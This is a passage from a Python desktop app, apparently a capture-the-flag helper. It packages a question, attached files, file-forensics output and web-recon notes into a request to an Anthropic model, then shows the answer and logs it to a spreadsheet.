            retry_attempts = int(self.retry_attempts_var.get().strip())
        except (ValueError, AttributeError):
            retry_attempts = 3
        max_steps = max(5, min(max_steps, 150))
        time_budget = max(30, min(time_budget, 900))
        retry_attempts = max(1, min(retry_attempts, 6))
        return max_steps, time_budget, retry_attempts

    def _run_analysis(self, question):
        try:
            content = [{"type": "text", "text": question}]
            filenames = []

            if self.web_recon_text:
                content.insert(0, {"type": "text", "text": f"[Web recon]\n{self.web_recon_text}"})

            # Attach every file the user selected — content is built in
            # reverse order via insert(0, ...) so it ends up: file 1, file 2,
            # ..., web recon, question (question stays last/most prominent).
            for path in reversed(self.attached_paths):
                filename = os.path.basename(path)
                filenames.append(filename)

                forensics_text = self.file_forensics_map.get(path)
                if forensics_text:
                    content.insert(0, {
                        "type": "text",
                        "text": f"[File forensics for {filename}]\n{forensics_text}",
                    })

                mime, _ = mimetypes.guess_type(path)
                if mime and mime.startswith("image/"):
                    with open(path, "rb") as f:
                        b64 = base64.b64encode(f.read()).decode()
                    content.insert(0, {
                        "type": "image",
                        "source": {"type": "base64", "media_type": mime, "data": b64},
                    })
                else:
                    # Try to include as text context (truncate to keep cost down);
                    # binary files already got a hex dump via forensics above.
                    try:
                        with open(path, "r", errors="strict") as f:
                            text_data = f.read(20000)
                        content.insert(0, {
                            "type": "text",
                            "text": f"[Attached file: {filename}]\n{text_data}",
                        })
                    except Exception:
                        pass  # binary — hex dump from forensics already covers it

            model_id = MODEL_OPTIONS[self.model_var.get()]
            response = self.client.messages.create(
                model=model_id,
                max_tokens=1500,
                system=SYSTEM_PROMPT,
                messages=[{"role": "user", "content": content}],
            )
            full_text = "".join(b.text for b in response.content if b.type == "text")
            answer = extract_answer_line(full_text)

            category = self.category_var.get()
            append_to_excel(category, question, ", ".join(filenames) or None, answer, full_text)

            self.after(0, self._show_result, full_text)
        except anthropic.APIStatusError as e:
            self.after(0, self._show_error, f"API error ({e.status_code}): {e.message}")
        except Exception as e:
            self.after(0, self._show_error, str(e))

    def _show_result(self, full_text):
        self._set_output(full_text)
        extras = []
        if self.web_recon_text:
            extras.append("web recon")
        if self.file_forensics_map:
            extras.append(f"{len(self.attached_paths)} file(s)")
        extra_note = f" (used {', '.join(extras)})" if extras else ""
        self.status_label.config(text=f"Saved to answers.xlsx ✓{extra_note}")
        self.solve_btn.config(state="normal")

    def _show_error(self, msg):
        self.status_label.config(text="Error")
        self.solve_btn.config(state="normal")
        messagebox.showerror("Analysis failed", msg)

    def _set_output(self, text):
        self.output_box.config(state="normal")
        self.output_box.delete("1.0", "end")
        for line in text.splitlines(keepends=True):
            if line.strip().upper().startswith("ANSWER:"):
                self.output_box.insert("end", line, "answer")
            else:
                self.output_box.insert("end", line)
        self.output_box.config(state="disabled")


if __name__ == "__main__":
    ensure_excel()
    app = CTFApp()
    app.mainloop()